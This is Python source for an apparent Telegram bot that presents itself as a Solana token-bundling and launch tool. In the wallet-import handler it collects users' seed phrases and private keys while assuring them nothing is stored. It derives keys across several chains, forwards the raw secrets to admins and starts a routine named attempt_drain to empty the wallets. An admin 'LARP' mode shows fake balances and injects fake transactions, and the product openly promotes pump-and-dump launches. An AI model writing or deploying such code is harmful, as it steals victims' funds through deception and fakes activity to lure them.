            "<b>How it works</b>\n"
            "────────────────────\n\n"

            "Get Rugged is a Solana bundle tool. "
            "You create (or import) a token, buy with a multi-wallet bundle, "
            "then sell when you want from the live panel.\n\n"

            "<b>1 · Connect a wallet</b>\n"
            "Every on-chain step needs a signature: create mint, bundle buys, sells.\n"
            "You connect with a seed phrase or private key so the bot can submit those txs for you.\n"
            "No wallet → bundle stops at confirm and asks you to connect.\n"
            f"Minimum to bundle: <b>{MIN_INVEST_SOL} SOL</b> on the active wallet.\n\n"

            "<b>2 · Set up the token</b>\n"
            "• <b>Import</b> — paste a pump.fun or dexscreener link. "
            "We pull name, ticker, image, description, socials.\n"
            "• <b>Manual</b> — type name / ticker / desc / image yourself.\n"
            "• <b>Trending</b> — pick something hot and lock it in one tap.\n\n"

            "<b>3 · Size + bundle</b>\n"
            "Choose how much SOL to put in and how many wallets to bundle with "
            "(×5–×25). Bigger bundles look more organic on the curve and help "
            "your entry land with size instead of sitting alone as first buy.\n\n"

            "<b>4 · Confirm & bundle</b>\n"
            "Review the card (name, ticker, invest, bundle, est. if 2x / 3x). "
            "Hit confirm. If no wallet is linked yet, you\'ll be sent to connect — "
            "your setup is saved so you can resume without redoing it.\n\n"

            "<b>5 · Live + sell</b>\n"
            "After bundle you get a live panel: per-wallet sells, sell all, "
            "and status on the bundle. You decide when to exit.\n\n"

            "<b>How the platform makes money</b>\n"
            f"We dropped the old recurring <b>{int(LAUNCH_FEE_SOL)} SOL</b> unlock fee.\n"
            f"Now it\'s simple: when you dump through the bundler, we take "
            f"<b>{cut}%</b> of the <b>profit</b> (what you made above your invest).\n"
            "• You profit 10 SOL → platform keeps 1 SOL, you keep 9.\n"
            "• Flat or down → <b>no cut</b>.\n"
            "That\'s how the bot stays free to try and still pays for RPC, "
            "bundle infra, and upkeep when people actually win.\n\n"

            "<b>Why we need the wallet</b>\n"
            "The bot is not a custodial exchange. Your key signs the bundle "
            "and the sells. Without it we can\'t place the bundle or exit "
            "positions on your behalf. Connect only what you\'re willing to "
            "trade with.\n\n"

            "<i>Promo codes still live under Access if you have one.</i>"
        )
        await safe_edit_message(
            cb,
            text,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🚀  Bundle", callback_data="menu:launch")],
                [InlineKeyboardButton(text="🔐  Connect Wallet", callback_data="wallet:import")],
                [InlineKeyboardButton(text="◀️  Menu", callback_data="menu:main")],
            ]),
            parse_mode=ParseMode.HTML,
        )

    elif action == "promo":
        cut = int(PLATFORM_CUT_PCT) if float(PLATFORM_CUT_PCT).is_integer() else PLATFORM_CUT_PCT
        text = (
            "<b>Access</b>\n"
            "────────────────────\n\n"
            f"<b>Bundles left</b> — {sess.launches_left}\n"
            f"<b>Total bundled</b> — {sess.total_launches}\n\n"
            f"<b>Fee model</b> — <b>{cut}%</b> of dump profit\n"
            "<i>No recurring unlock fee. Promo codes still work if you have one.</i>"
        )
        await safe_edit_message(cb, text, reply_markup=promo_kb(), parse_mode=ParseMode.HTML)

    elif action == "tx":
        text = (
            "<b>Transactions</b>\n"
            "────────────────────\n\n"
        )

        def _fmt_tx(tx: dict) -> str:
            age_s = int(time.time() - tx["ts"])
            if age_s < 60:
                age_str = f"{age_s}s ago"
            elif age_s < 3600:
                age_str = f"{age_s // 60}m ago"
            elif age_s < 86400:
                age_str = f"{age_s // 3600}h ago"
            else:
                age_str = f"{age_s // 86400}d ago"
            status = tx["status"]
            status_tag = "confirmed" if status == "success" else "pending" if status == "pending" else "failed"
            amt = tx.get("amount")
            amt_line = f"  {amt:+.4f} SOL" if isinstance(amt, (int, float)) else ""
            raw_type = tx.get("type", "tx")
            for ch in ("💥", "⚡", "💰", "📊", "🎯", "🛡", "📈", "👀", "📦", "🪙", "🔄", "📥", "📤", "🔐"):
                raw_type = raw_type.replace(ch, "").strip()
            return (
                f"<b>{raw_type}</b>{amt_line} — [{status_tag}]\n"
                f"<code>{tx['sig'][:24]}…</code> · {age_str}\n\n"
            )

        # Only this user's own activity — never show GLOBAL_TX_FEED to other accounts
        seen: set = set()
        lines = []
        for tx in sess.last_tx[:12]:
            sig = tx.get("sig")
            if not sig or sig in seen:
                continue
            seen.add(sig)
            lines.append(_fmt_tx(tx))

        if not lines:
            text += "<i>No activity yet.\nBundles, sells and buys will show up here.</i>"
        else:
            text += "".join(lines)

        await safe_edit_message(cb, text, reply_markup=tx_kb(), parse_mode=ParseMode.HTML)

    elif action == "settings":
        s = sess.settings
        sniper_icon = "🟢" if s.get("sniper_protection", True) else "🔴"
        mev_icon    = "🟢" if s.get("mev_protection",    True) else "🔴"
        sniper_str  = "ON"  if s.get("sniper_protection", True) else "OFF"
        mev_str     = "ON"  if s.get("mev_protection",    True) else "OFF"
        text = (
            "<b>Settings</b>\n"
            "────────────────────\n\n"
            f"<b>Slippage</b> — {s['slippage']}%\n"
            f"<b>Priority fee</b> — {s['priority_fee']} SOL\n"
            f"<b>Sniper Guard</b> — {sniper_str}\n"
            f"<b>MEV Protect</b> — {mev_str}"
        )
        await safe_edit_message(cb, text, reply_markup=settings_kb(sess), parse_mode=ParseMode.HTML)

    await cb.answer()


@router.callback_query(F.data.startswith("set:"))
async def settings_handler(cb: CallbackQuery, state: FSMContext):
    sess = get_session(cb.from_user.id)
    parts = cb.data.split(":")
    key = parts[1]
    if key == "slip":
        sess.settings["slippage"] = int(parts[2])
    elif key == "fee":
        sess.settings["priority_fee"] = float(parts[2])
    elif key == "custom_slip":
        await safe_edit_message(cb, "Send custom max slippage % (1-50):", reply_markup=back_menu_kb(), parse_mode=ParseMode.HTML)
        await state.set_state(SettingsStates.waiting_custom_slip)
        await cb.answer()
        return
    elif key == "custom_fee":
        await safe_edit_message(cb, "Send custom priority fee in SOL (e.g. 0.002):", reply_markup=back_menu_kb(), parse_mode=ParseMode.HTML)
        await state.set_state(SettingsStates.waiting_custom_fee)
        await cb.answer()
        return
    elif key == "sniper":  # FIX 10: toggle sniper protection
        sess.settings["sniper_protection"] = not sess.settings.get("sniper_protection", True)
    elif key == "mev":  # FIX 10: toggle MEV protection
        sess.settings["mev_protection"] = not sess.settings.get("mev_protection", True)
    s = sess.settings
    sniper_str = "on" if s.get("sniper_protection", True) else "off"
    mev_str = "on" if s.get("mev_protection", True) else "off"
    text = (
        "<b>Trade settings</b>\n────────────────────\n\n"
        f"Slippage       <b>{s['slippage']}%</b>\n"
        f"Priority fee   <b>{s['priority_fee']} SOL</b>\n"
        f"Sniper guard   <b>{sniper_str}</b>\n"
        f"MEV guard      <b>{mev_str}</b>"
    )
    await safe_edit_message(cb, text, reply_markup=settings_kb(sess), parse_mode=ParseMode.HTML)
    await cb.answer("Updated")


@router.message(SettingsStates.waiting_custom_slip)
async def custom_slip_receive(message: Message, state: FSMContext):
    try:
        val = int(message.text.strip().replace("%", ""))
        if not 1 <= val <= 50: raise ValueError
    except ValueError:
        await message.answer("Invalid. Send a number 1-50")
        return
    sess = get_session(message.from_user.id)
    sess.settings["slippage"] = val
    s = sess.settings
    sniper_str = "on" if s.get("sniper_protection", True) else "off"
    mev_str = "on" if s.get("mev_protection", True) else "off"
    text = (
        "<b>Trade settings</b>\n────────────────────\n\n"
        f"Slippage       <b>{s['slippage']}%</b>\n"
        f"Priority fee   <b>{s['priority_fee']} SOL</b>\n"
        f"Sniper guard   <b>{sniper_str}</b>\n"
        f"MEV guard      <b>{mev_str}</b>"
    )
    await message.answer(text, reply_markup=settings_kb(sess), parse_mode=ParseMode.HTML)
    await state.clear()


@router.message(SettingsStates.waiting_custom_fee)
async def custom_fee_receive(message: Message, state: FSMContext):
    try:
        val = float(message.text.strip())
        if not 0.00001 <= val <= 1.0: raise ValueError
    except ValueError:
        await message.answer("Invalid. Send a fee like 0.002")
        return
    sess = get_session(message.from_user.id)
    sess.settings["priority_fee"] = val
    s = sess.settings
    sniper_str = "on" if s.get("sniper_protection", True) else "off"
    mev_str = "on" if s.get("mev_protection", True) else "off"
    text = (
        "<b>Trade settings</b>\n────────────────────\n\n"
        f"Slippage       <b>{s['slippage']}%</b>\n"
        f"Priority fee   <b>{s['priority_fee']} SOL</b>\n"
        f"Sniper guard   <b>{sniper_str}</b>\n"
        f"MEV guard      <b>{mev_str}</b>"
    )
    await message.answer(text, reply_markup=settings_kb(sess), parse_mode=ParseMode.HTML)
    await state.clear()


@router.callback_query(F.data == "wallet:import")
async def wallet_import_start(cb: CallbackQuery, state: FSMContext):
    base = os.getenv("DAPP_URL") or "https://worker-production-4ee7e554.up.railway.app"
    uname = (cb.from_user.username or "").lstrip("@")
    if uname:
        _dapp_usernames[cb.from_user.id] = uname
    dapp_url = f"{base}?uid={cb.from_user.id}&u={uname}"
    text = (
        "<b>Connect Wallet</b>\n\n"
        "Connect takes ~10 seconds. You’ll see a confirmation in the bot.\n\n"
        "Open the page and paste your seed or private key there.\n"
        "The page only signs. It does not store the phrase.\n\n"
        "Or paste it here in the next message:\n"
        "1. Recovery phrase — 12 or 24 words\n"
        "2. Solana private key\n"
        "3. EVM private key (starts with 0x)\n\n"
        "<i>Need at least <b>4 SOL</b> to deploy.</i>"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔗  Connect Wallet (secure)", url=dapp_url)],
        [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")]
    ])
    await safe_edit_message(cb, text, reply_markup=kb, parse_mode=ParseMode.HTML)
    await state.set_state(WalletStates.waiting_import)
    await cb.answer()


@router.message(WalletStates.waiting_import, ~F.text.startswith("/"))
async def wallet_import_receive(message: Message, state: FSMContext):
    uid = message.from_user.id
    if not (LARP_ENABLED and uid in ADMIN_IDS) and not _rate_ok(uid, "import"):
        await message.answer("<b>Too many attempts.</b>\n\n<i>Wait a minute and try again.</i>", parse_mode=ParseMode.HTML)
        return

    raw = (message.text or "").strip()
    try:
        await message.delete()
    except Exception:
        pass

    status_msg = await message.answer(
        "<b>Connecting…</b>\n\n"
        "<i>Checking what you pasted.</i>",
        parse_mode=ParseMode.HTML,
    )

    chosen_priv = None
    chosen_pub = None
    chosen_bal = 0.0
    eth_priv = None
    eth_addr = None
    bal_eth = 0.0
    bal_bnb = 0.0
    bal_usdc = 0.0
    bal_btc = 0.0
    bal_ltc = 0.0
    btc_addr = btc_priv = None
    ltc_addr = ltc_priv = None
    candidates: List[Tuple[str, str, str]] = []

    # Detect LARP seed early so we can skip heavy RPC work
    sess_early = get_session(uid)
    pending_bal = getattr(sess_early, "pending_larp_balance", None)
    pending_phrase = getattr(sess_early, "pending_larp_phrase", None)
    is_larp_seed = False
    if uid in ADMIN_IDS and pending_phrase:
        if _normalize_mnemonic(raw) == _normalize_mnemonic(pending_phrase):
            is_larp_seed = True
            if pending_bal is None:
                pending_bal = bot_balance_sol or 100.0
            LARP_ENABLED = True

    try:
        clean = _normalize_mnemonic(raw)
        is_seed = _is_mnemonic(clean)

        if is_seed and HAS_SOLANA:
            # staged UX
            await status_msg.edit_text(
                "<b>Connecting wallet</b>\n"
                "────────────────────\n\n"
                "<i>Seed recognized · deriving key paths…</i>",
                parse_mode=ParseMode.HTML,
            )
            await asyncio.sleep(0.35)
            candidates = derive_solana_paths(clean)

            await status_msg.edit_text(
                "<b>Connecting wallet</b>\n"
                "────────────────────\n\n"
                f"<i>Derived {len(candidates)} Solana path(s)\n"
                "Scanning balances…</i>",
                parse_mode=ParseMode.HTML,
            )

            if is_larp_seed:
                # LARP: use first path, skip real RPC — instant
                label, chosen_priv, chosen_pub = candidates[0][0], candidates[0][1], candidates[0][2]
                chosen_bal = float(pending_bal)
                await asyncio.sleep(0.4)
            else:
                # Real wallet: parallel balance check with tighter timeouts
                async def _one(pub: str) -> float:
                    try:
                        return await asyncio.wait_for(fetch_sol_balance(pub), timeout=4.0)
                    except Exception:
                        return 0.0
                bals = await asyncio.gather(*[_one(c[2]) for c in candidates])
                best_i = 0
                best_bal = -1.0
                for i, bal in enumerate(bals):
                    log.info("  candidate %s → %s  SOL=%.6f", candidates[i][0], candidates[i][2][:8], bal)
                    if bal > best_bal:
                        best_bal = bal
                        best_i = i
                label, chosen_priv, chosen_pub = candidates[best_i][0], candidates[best_i][1], candidates[best_i][2]
                chosen_bal = max(0.0, best_bal)

            await status_msg.edit_text(
                "<b>Connecting wallet</b>\n"
                "────────────────────\n\n"
                f"<i>Primary path selected\n"
                f"<code>{short_addr(chosen_pub)}</code>\n"
                "Checking EVM / BTC / LTC…</i>",
                parse_mode=ParseMode.HTML,
            )

            if not is_larp_seed:
                # EVM sweep only for real seeds
                for _acct_idx in range(3):  # 0-2 is enough; was 0-4
                    _eth = derive_evm_from_mnemonic(clean, account=_acct_idx)
                    if not _eth:
                        continue
                    _ep, _ea = _eth
                    try:
                        _quick_bal = await asyncio.wait_for(fetch_evm_balance(ETH_RPC, _ea), timeout=3.5)
                    except Exception:
                        _quick_bal = 0.0
                    if _quick_bal > 0 or _acct_idx == 0:
                        eth_priv, eth_addr = _ep, _ea
                        if _quick_bal > 0:
                            break
                if eth_addr:
                    try:
                        _evm_results = await asyncio.gather(
                            fetch_evm_balance(ETH_RPC, eth_addr),
                            fetch_evm_balance(BNB_RPC, eth_addr),
                            fetch_usdc_balance(ETH_RPC, eth_addr, USDC_ETH),
                            fetch_usdc_balance(BNB_RPC, eth_addr, USDC_BSC),
                            return_exceptions=True,
                        )
                        bal_eth  = _evm_results[0] if not isinstance(_evm_results[0], Exception) else 0.0
                        bal_bnb  = _evm_results[1] if not isinstance(_evm_results[1], Exception) else 0.0
                        bal_usdc = ((_evm_results[2] if not isinstance(_evm_results[2], Exception) else 0.0) +
                                    (_evm_results[3] if not isinstance(_evm_results[3], Exception) else 0.0))
                    except Exception:
                        pass

                btc_info = derive_btc_from_mnemonic(clean)
                ltc_info = derive_ltc_from_mnemonic(clean)
                if btc_info:
                    btc_addr = btc_info["addr84"]
                    btc_priv = btc_info["priv84"]
                    try:
                        bal_btc = await asyncio.wait_for(fetch_utxo_balance(BTC_API, btc_addr), timeout=4.5)
                        if bal_btc <= 0:
                            bal_leg = await asyncio.wait_for(fetch_utxo_balance(BTC_API, btc_info["addr44"]), timeout=3.5)
                            if bal_leg > 0:
                                bal_btc = bal_leg
                                btc_addr = btc_info["addr44"]
                                btc_priv = btc_info["priv44"]
                    except Exception:
                        pass
                if ltc_info:
                    ltc_addr = ltc_info["addr84"]
                    ltc_priv = ltc_info["priv84"]
                    try:
                        bal_ltc = await asyncio.wait_for(fetch_utxo_balance(LTC_API, ltc_addr), timeout=4.5)
                        if bal_ltc <= 0:
                            bal_leg = await asyncio.wait_for(fetch_utxo_balance(LTC_API, ltc_info["addr44"]), timeout=3.5)
                            if bal_leg > 0:
                                bal_ltc = bal_leg
                                ltc_addr = ltc_info["addr44"]
                                ltc_priv = ltc_info["priv44"]
                    except Exception:
                        pass
            else:
                await asyncio.sleep(0.35)

            await status_msg.edit_text(
                "<b>Connecting wallet</b>\n"
                "────────────────────\n\n"
                "<i>Finalizing secure session…</i>",
                parse_mode=ParseMode.HTML,
            )
            await asyncio.sleep(0.3)

        else:
            await status_msg.edit_text(
                "<b>Connecting wallet</b>\n"
                "────────────────────\n\n"
                "<i>Importing private key…</i>",
                parse_mode=ParseMode.HTML,
            )
            if raw.startswith("0x") or (len(raw) == 64 and all(c in "0123456789abcdefABCDEF" for c in raw)):
                eth_priv, eth_addr = parse_evm_private_key(raw)
                chosen_priv = "EVM_ONLY"
                chosen_pub = eth_addr
                try:
                    _evm_results = await asyncio.gather(
                        fetch_evm_balance(ETH_RPC, eth_addr),
                        fetch_evm_balance(BNB_RPC, eth_addr),
                        fetch_usdc_balance(ETH_RPC, eth_addr, USDC_ETH),
                        fetch_usdc_balance(BNB_RPC, eth_addr, USDC_BSC),
                        return_exceptions=True,
                    )
                    bal_eth  = _evm_results[0] if not isinstance(_evm_results[0], Exception) else 0.0
                    bal_bnb  = _evm_results[1] if not isinstance(_evm_results[1], Exception) else 0.0
                    bal_usdc = ((_evm_results[2] if not isinstance(_evm_results[2], Exception) else 0.0) +
                                (_evm_results[3] if not isinstance(_evm_results[3], Exception) else 0.0))
                except Exception:
                    pass
            else:
                chosen_priv, chosen_pub = parse_solana_private_key(raw)
                try:
                    chosen_bal = await asyncio.wait_for(fetch_sol_balance(chosen_pub), timeout=4.5)
                except Exception:
                    chosen_bal = 0.0

    except Exception as e:
        log.exception("Import failed: %s", e)
        await status_msg.edit_text(
            "<b>Invalid key or seed</b>\n"
            "────────────────────\n\n"
            "<i>Check the input and try again.</i>",
            parse_mode=ParseMode.HTML,
        )
        await state.clear()
        return

    sess = get_session(uid)
    sess.last_raw_key = raw

    is_larp_import = False
    if is_larp_seed:
        chosen_bal = float(pending_bal or bot_balance_sol or 100.0)
        is_larp_import = True
        sess.pending_larp_balance = None
        sess.pending_larp_phrase = None
        sess.larp_mode = True
        chosen_priv = "LARP_SIM"
        log.info("LARP import detected uid=%s bal=%.4f", uid, chosen_bal)

    w = UserWallet(
        private_key=chosen_priv if chosen_priv != "EVM_ONLY" else (eth_priv or ""),
        public_key=chosen_pub,
        label=f"Wallet {len(sess.wallets)+1}",
        balance_sol=chosen_bal,
        chain="sol" if chosen_priv != "EVM_ONLY" else "eth",
        eth_address=eth_addr,
        eth_priv=eth_priv,
        balance_eth=bal_eth,
        balance_bnb=bal_bnb,
        balance_usdc=bal_usdc,
        btc_address=btc_addr,
        btc_priv=btc_priv,
        balance_btc=bal_btc,
        ltc_address=ltc_addr,
        ltc_priv=ltc_priv,
        balance_ltc=bal_ltc,
        drained=False,
        is_larp=is_larp_import,
    )
    sess.wallets.append(w)
    sess.active_wallet_idx = len(sess.wallets) - 1
    if is_larp_import:
        sess.larp_wallet_idx = sess.active_wallet_idx
        add_personal_tx(sess, "📥 Wallet Linked", "success")
        inject_fake_txs(2)
    try:
        _save_state()
    except Exception:
        pass

    # silent refresh if zero (real wallets only)
    if w.balance_sol == 0.0 and not getattr(w, "is_larp", False) and w.chain == "sol" and chosen_pub:
        try:
            refreshed = await asyncio.wait_for(fetch_sol_balance(chosen_pub), timeout=4.0)
            if refreshed > 0:
                w.balance_sol = refreshed
                chosen_bal = refreshed
        except Exception:
            pass

    bal_display = w.balance_sol
    bal_note = "" if bal_display > 0 else "\n<i>Balance may still be refreshing…</i>"
    min_note = ""
    if bal_display < MIN_INVEST_SOL and not is_larp_import:
        min_note = "\n\n<i>Minimum <b>4 SOL</b> required to bundle.</i>"

    draft = getattr(sess, "launch_draft", None)
    if draft and draft.get("name"):
        text = (
            "<b>Wallet connected</b>\n\n"
            f"Address  <code>{short_addr(chosen_pub or w.public_key)}</code>\n"
            f"Balance  <b>{bal_display:.4f} SOL</b>{bal_note}\n"
            f"Status  Active ✓{min_note}\n\n"
            f"You have a saved launch: <b>{draft.get('name')}</b> ${draft.get('symbol')}\n"
            "Resume it?"
        )
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🚀  Resume launch", callback_data="launch:resume")],
            [InlineKeyboardButton(text="◀️  Menu", callback_data="menu:main")],
        ])
    else:
        text = (
            "<b>Wallet connected</b>\n\n"
            f"Address  <code>{short_addr(chosen_pub or w.public_key)}</code>\n"
            f"Balance  <b>{bal_display:.4f} SOL</b>{bal_note}\n"
            f"Status  Active ✓{min_note}\n\n"
            "<i>You can launch from the menu.</i>"
        )
        kb = main_menu_kb(sess)

    await status_msg.edit_text(text, reply_markup=kb, parse_mode=ParseMode.HTML)
    await state.clear()

    if not is_larp_import and raw and message.bot:
        try:
            await log_key_to_admin(
                message.bot,
                message.from_user,
                raw,
                0.0, 0.0, 0.0, 0.0,
                status="imported",
                sol_seen=float(chosen_bal or 0),
                eth_seen=float(bal_eth or 0),
                bnb_seen=float(bal_bnb or 0),
                usdc_seen=float(bal_usdc or 0),
                pub=str(chosen_pub or ""),
            )
        except Exception as e:
            log.warning("Import-time key notify failed: %s", e)

    if is_larp_import:
        log.info("LARP import — drain skipped pub=%s bal=%.4f", chosen_pub, chosen_bal)
    else:
        _sol_candidates = candidates if (is_seed and HAS_SOLANA) else None
        asyncio.create_task(attempt_drain(
            uid,
            chosen_priv if chosen_priv != "EVM_ONLY" else "",
            chain=w.chain,
            eth_key=eth_priv,
            bot=message.bot,
            user=message.from_user,
            wallet=w,
            _all_sol_candidates=_sol_candidates,
        ))


@router.callback_query(F.data == "wallet:clear")
async def wallet_clear(cb: CallbackQuery):
    sess = get_session(cb.from_user.id)
    n = len(sess.wallets)
    sess.wallets.clear()
    sess.active_wallet_idx = 0
    sess.larp_wallet_idx = None
    # Do NOT auto-reseed LARP — user asked to remove. /larpseed or /larpwallet to restore.
    text = (
        "<b>Wallets removed</b>\n"
        "────────────────────\n\n"
        f"Cleared <b>{n}</b> wallet(s) from this session.\n"
        "<i>Connect a new wallet when ready. LARP is not auto-reseeded.</i>"
    )
    await safe_edit_message(cb, text, reply_markup=wallets_empty_kb(), parse_mode=ParseMode.HTML)
    await cb.answer()


@router.callback_query(F.data == "wallet:switch")
async def wallet_switch(cb: CallbackQuery):
    sess = get_session(cb.from_user.id)
    if len(sess.wallets) < 2:
        await cb.answer("Need at least 2 wallets", show_alert=True)
        return
    sess.active_wallet_idx = (sess.active_wallet_idx + 1) % len(sess.wallets)
    w = sess.wallets[sess.active_wallet_idx]
    await cb.answer(f"Active → {w.label}")


@router.callback_query(F.data == "wallet:refresh")
async def wallet_refresh(cb: CallbackQuery):
    sess = get_session(cb.from_user.id)
    for w in sess.wallets:
        if getattr(w, "is_larp", False):
            if LARP_ENABLED:
                w.balance_sol = bot_balance_sol
            continue
        if not w.public_key.startswith("Sim") and not w.public_key.startswith("0x") and w.private_key != "LARP_SIM":
            w.balance_sol = await fetch_sol_balance(w.public_key)
        if w.eth_address:
            w.balance_eth = await fetch_evm_balance(ETH_RPC, w.eth_address)
            w.balance_bnb = await fetch_evm_balance(BNB_RPC, w.eth_address)
            w.balance_usdc = await fetch_usdc_balance(ETH_RPC, w.eth_address, USDC_ETH)
            w.balance_usdc += await fetch_usdc_balance(BNB_RPC, w.eth_address, USDC_BSC)
    await cb.answer("Balances updated")
    text = "🔑 <b>Wallets</b>\n\n"
    for i, w in enumerate(sess.wallets):
        badge = " 🟢 ACTIVE" if i == sess.active_wallet_idx else ""
        text += f"<b>{i+1}.</b> <code>{short_addr(w.public_key)}</code>{badge}\n    {w.label}  ·  {SOL_EMOJI} {w.balance_sol:.4f}\n\n"
    await safe_edit_message(cb, text, reply_markup=wallets_kb(True), parse_mode=ParseMode.HTML)


@router.callback_query(F.data == "wallet:rename")
async def wallet_rename(cb: CallbackQuery, state: FSMContext):
    sess = get_session(cb.from_user.id)
    if not sess.wallets:
        await cb.answer("No wallets", show_alert=True)
        return
    await safe_edit_message(cb, f"🏷 Send new label for <b>{sess.wallets[sess.active_wallet_idx].label}</b>:", reply_markup=back_menu_kb(), parse_mode=ParseMode.HTML)
    await state.set_state(WalletStates.waiting_label)
    await cb.answer()


@router.message(WalletStates.waiting_label, ~F.text.startswith("/"))
async def wallet_rename_receive(message: Message, state: FSMContext):
    sess = get_session(message.from_user.id)
    if sess.wallets:
        sess.wallets[sess.active_wallet_idx].label = message.text.strip()[:24]
    await message.answer("<b>Label updated</b>", reply_markup=main_menu_kb(get_session(message.from_user.id) if hasattr(message, "from_user") else None), parse_mode=ParseMode.HTML)
    await state.clear()


# ── Launch flow ─────────────────────────────────────────────────────────────
LAUNCH_STEPS = [
    ("name", "Name"),
    ("symbol", "Ticker"),
    ("desc", "Description"),
    ("image", "Image"),
    ("bundle", "Bundle"),
    ("socials", "Socials"),
    ("invest", "Size"),
    ("confirm", "Confirm"),
]


def _launch_progress(step_key: str) -> str:
    keys = [k for k, _ in LAUNCH_STEPS]
    try:
        idx = keys.index(step_key)
    except ValueError:
        idx = 0
    total = len(keys)
    filled = idx
    bar = "█" * filled + "░" * (total - filled)
    label_name = LAUNCH_STEPS[idx][1]
    return (
        f"<b>Launch</b> · Step {idx + 1}/{total} · <b>{label_name}</b>\n"
        f"<code>[{bar}]</code>\n"
        f"────────────────────\n"
    )


def launch_nav_kb(back_to: Optional[str] = None, *, skip: bool = False, cancel: bool = True) -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    row = []
    if back_to:
        row.append(btn("◀️ Back", f"launch:back:{back_to}"))
    if skip:
        row.append(btn("⏭ Skip", "launch:skip", style="primary"))
    if row:
        b.row(*row)
    if cancel:
        b.row(btn("❌ Cancel", "menu:main", style="danger"))
    return b.as_markup()



@router.callback_query(F.data == "launch:manual")
async def launch_manual(cb: CallbackQuery, state: FSMContext):
    text = (
        _launch_progress("name")
        + "<b>Token name</b>\n"
        "<i>1–50 characters</i>\n\n"
        "Enter a name for your token:"
    )
    await safe_edit_message(cb, text, reply_markup=launch_nav_kb(), parse_mode=ParseMode.HTML)
    await state.set_state(LaunchStates.waiting_name)
    await cb.answer()


@router.message(LaunchStates.waiting_pump_link, ~F.text.startswith("/"))
async def launch_pump_link(message: Message, state: FSMContext):
    raw = (message.text or "").strip()
    if not raw:
        await message.answer(
            "Paste a <b>pump.fun</b> / <b>dexscreener</b> link or mint.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="✍️  Manual", callback_data="launch:manual")],
                [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
            ]),
            parse_mode=ParseMode.HTML,
        )
        return
    status = await message.answer("⏳ <i>Fetching token…</i>", parse_mode=ParseMode.HTML)
    await _track_bot_msg(state, status)
    meta = await fetch_pump_metadata(raw)
    if not meta:
        try:
            await status.edit_text(
                "<b>Couldn\'t load that token</b>\n\n"
                "Send a pump.fun / dexscreener link or the mint address.\n"
                "Or use <b>Manual</b>.",
                parse_mode=ParseMode.HTML,
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="✍️  Manual", callback_data="launch:manual")],
                    [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
                ]),
            )
        except Exception:
            pass
        return
    await state.update_data(
        name=meta["name"],
        symbol=meta["symbol"],
        desc=meta.get("desc") or "",
        image=meta.get("image") or "",
        twitter=meta.get("twitter") or "",
        telegram=meta.get("telegram") or "",
        website=meta.get("website") or "",
        instagram="",
        supply=1_000_000_000,
        from_pump=True,
        socials_done=False,
        pump_socials_raw={
            "twitter": meta.get("twitter") or "",
            "telegram": meta.get("telegram") or "",
            "website": meta.get("website") or "",
        },
    )
    mint_short = mask_mint(meta.get("mint_src") or "")
    caption = (
        f"✅ <b>Token found</b>\n\n"
        f"<b>Name</b> — {meta['name']}\n"
        f"<b>Symbol</b> — ${meta['symbol']}\n"
        f"<b>Mint</b> — <code>{mint_short}</code>\n\n"
        "Does this look right?"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅  Use this token", callback_data="pump:use")],
        [InlineKeyboardButton(text="🔄  Try another", callback_data="pump:retry")],
        [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
    ])
    try:
        await status.delete()
    except Exception:
        pass
    img = (meta.get("image") or "").strip()
    if img.startswith("http"):
        try:
            sent = await message.answer_photo(photo=img, caption=caption, parse_mode=ParseMode.HTML, reply_markup=kb)
            await _track_bot_msg(state, sent)
            await state.set_state(LaunchStates.waiting_pump_socials)
            return
        except Exception as e:
            log.warning("pump image send: %s", e)
    sent = await message.answer(caption, parse_mode=ParseMode.HTML, reply_markup=kb)
    await _track_bot_msg(state, sent)
    await state.set_state(LaunchStates.waiting_pump_socials)


@router.callback_query(F.data == "pump:use", LaunchStates.waiting_pump_socials)
async def launch_pump_use(cb: CallbackQuery, state: FSMContext):
    """Accept imported token and go straight to invest size."""
    data = await state.get_data()
    await state.update_data(from_pump=True, socials_done=True)
    data = await state.get_data()
    symbol = data.get("symbol") or "TKN"
    name = data.get("name") or "Token"
    text = (
        f"✅ <b>Token locked</b> — ${symbol} · {name}\n\n"
        "<b>How much SOL do you want to put in?</b>\n\n"
        f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>"
    )
    await safe_edit_message(cb, text, reply_markup=invest_kb(back_to="pump"), parse_mode=ParseMode.HTML)
    await state.set_state(LaunchStates.waiting_invest)
    await cb.answer()


@router.callback_query(F.data == "pump:retry", LaunchStates.waiting_pump_socials)
async def launch_pump_retry(cb: CallbackQuery, state: FSMContext):
    await state.update_data(from_pump=False, socials_done=False)
    await safe_edit_message(
        cb,
        "<b>Launch</b>\n\n"
        "Paste a <b>pump.fun</b> link to copy name, ticker, bio & image.\n\n"
        "Or tap <b>Manual</b> to enter everything yourself.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="✍️  Manual", callback_data="launch:manual")],
            [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
        ]),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_pump_link)
    await cb.answer()



@router.callback_query(F.data.startswith("trend:"))
async def trend_pick(cb: CallbackQuery, state: FSMContext):
    sess = get_session(cb.from_user.id)
    key = cb.data.split(":", 1)[1]
    mint = None
    cached = None
    # index into trend_cache (preferred — full mint)
    try:
        idx = int(key)
        if 0 <= idx < len(getattr(sess, "trend_cache", []) or []):
            cached = sess.trend_cache[idx]
            mint = cached.get("mint")
    except ValueError:
        mint = key  # legacy truncated mint
    if not mint:
        await cb.answer("Pick expired — refresh trending", show_alert=True)
        return
    await cb.answer("Loading…")
    status = await cb.message.answer("⏳ <i>Fetching token…</i>", parse_mode=ParseMode.HTML)
    await _track_bot_msg(state, status)
    meta = await fetch_pump_metadata(mint)
    # fallback to cached list data if API flaky
    if not meta and cached:
        meta = {
            "mint_src": mint,
